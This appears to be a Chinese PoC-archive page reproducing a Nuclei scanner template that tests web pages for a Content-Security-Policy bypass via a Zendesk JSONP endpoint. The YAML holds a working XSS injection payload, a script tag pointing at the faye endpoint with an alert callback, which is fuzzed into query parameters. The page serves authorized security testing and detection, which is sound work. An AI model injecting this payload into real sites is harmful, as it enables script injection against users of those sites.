---
title: 'zendesk-thiscanbeanything-csp-bypass: Content-Security-Policy Bypass - Zendesk ThisCanBeAnything'
cve: ''
severity: 中危
type: ''
vendor: ''
product: zendesk
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/zendesk-thiscanbeanything-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/CUZwx2DkbGIaPIy7DBhvELp38CjRN5AzrEIfv3HHON0HrTHbLhuWvyprGnxDj8ViTdeihzKM4zhIdiQBj25a11VOephG6jBlIywuQAuNCLnkqp-IAi8Px4EqM_qz3rV0wiPO-mJbDe1A5w
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://github.com/ACK-J/CSP-B-Gone/blob/main/data.tsv
- https://github.com/projectdiscovery/nuclei-templates
- https://developer.zendesk.com/documentation/zendesk-web-widget-sdks/sdks/web/csp/
- https://support.zendesk.com/hc/en-us/articles/5436016355738-Does-Zendesk-support-CSP-headers
---

# zendesk-thiscanbeanything-csp-bypass: Content-Security-Policy Bypass - Zendesk ThisCanBeAnything

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CUZwx2DkbGIaPIy7DBhvELp38CjRN5AzrEIfv3HHON0HrTHbLhuWvyprGnxDj8ViTdeihzKM4zhIdiQBj25a11VOephG6jBlIywuQAuNCLnkqp-IAi8Px4EqM_qz3rV0wiPO-mJbDe1A5w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：zendesk
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: zendesk-thiscanbeanything-csp-bypass

info:
  name: Content-Security-Policy Bypass - Zendesk ThisCanBeAnything
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,zendesk-thiscanbeanything,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "zendesk.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: zendesk_thiscanbeanything_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://thiscanbeanything.zendesk.com/sc/faye/?message=[{%22channel%22:%22%22}]&jsonp=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "zendesk_thiscanbeanything_csp_xss == true"
# digest: 4b0a00483046022100d3cc0985b3183d76d0f1efd394275b257c37ff77288d29df11678fcbdb8fe7ce022100c3611f634140a92eda963412b6bf179ad0f24bc2e3509925a21a0485437fcd7e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zendesk-thiscanbeanything-csp-bypass-content-security-policy-bypass-zendesk-thiscanbeanyth.yaml`](../../pocs/2025/2025_zendesk-thiscanbeanything-csp-bypass-content-security-policy-bypass-zendesk-thiscanbeanyth.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/zendesk-thiscanbeanything-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
- https://github.com/ACK-J/CSP-B-Gone/blob/main/data.tsv
- https://github.com/projectdiscovery/nuclei-templates
- https://developer.zendesk.com/documentation/zendesk-web-widget-sdks/sdks/web/csp/
- https://support.zendesk.com/hc/en-us/articles/5436016355738-Does-Zendesk-support-CSP-headers
